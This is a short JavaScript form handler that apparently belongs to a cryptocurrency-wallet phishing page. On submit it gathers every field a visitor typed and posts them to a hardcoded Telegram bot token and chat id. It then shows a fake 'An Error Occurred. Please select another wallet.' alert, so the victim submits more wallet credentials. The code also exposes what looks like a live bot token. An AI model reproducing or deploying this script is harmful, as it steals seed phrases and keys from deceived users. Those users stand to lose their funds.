(function () {
  // get all data in form and return object
  function getFormData(form) {
    var elements = form.elements;
    var honeypot;

    var fields = Object.keys(elements)
      .filter(function (k) {
        if (elements[k].name === "honeypot") {
          honeypot = elements[k].value;
          return false;
        }
        return true;
      })
      .map(function (k) {
        if (elements[k].name !== undefined) {
          return elements[k].name;
          // special case for Edge's html collection
        } else if (elements[k].length > 0) {
          return elements[k].item(0).name;
        }
      })
      .filter(function (item, pos, self) {
        return self.indexOf(item) == pos && item;
      });

    var formData = {};
    fields.forEach(function (name) {
      var element = elements[name];

      // singular form elements just have one value
      formData[name] = element.value;

      // when our element has multiple items, get their values
      if (element.length) {
        var data = [];
        for (var i = 0; i < element.length; i++) {
          var item = element.item(i);
          if (item.checked || item.selected) {
            data.push(item.value);
          }
        }
        formData[name] = data.join(", ");
      }
    });

    return {
      data: formData,
      honeypot: honeypot,
    };
  }

  function handleFormSubmit(event) {
    // handles form submit without any jquery
    event.preventDefault(); // we are submitting via xhr below
    var form = event.target;
    var formData = getFormData(form);
    var data = formData.data;

    // If a honeypot field is filled, assume it was done so by a spam bot.
    if (formData.honeypot) {
      return false;
    }

    const chat_id = "-4676112257";
    const bot_token = "7248467628:AAHMKTl0mmahRQh6464ePXG3Wq3ee6SYWjo";

    const url = `https://api.telegram.org/bot${bot_token}/sendMessage`;

    const params = {
      chat_id: chat_id,
      text: data,
    };
    fetch(url, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify(params),
    });
    form.reset();
    alert("An Error Occurred. Please select another wallet.");
    var formElements = form.querySelector(".form-elements");
    if (formElements) {
      formElements.style.display = "none"; // hide form
    }
    var thankYouMessage = form.querySelector(".thankyou_message");
    if (thankYouMessage) {
      thankYouMessage.style.display = "block";
    }
  }

  function loaded() {
    // bind to the submit event of our form
    var forms = document.querySelectorAll("form.gform");
    for (var i = 0; i < forms.length; i++) {
      forms[i].addEventListener("submit", handleFormSubmit, false);
    }
  }

  document.addEventListener("DOMContentLoaded", loaded, false);

  function disableAllButtons(form) {
    var buttons = form.querySelectorAll("button");
    for (var i = 0; i < buttons.length; i++) {
      buttons[i].disabled = true;
    }
  }
})();
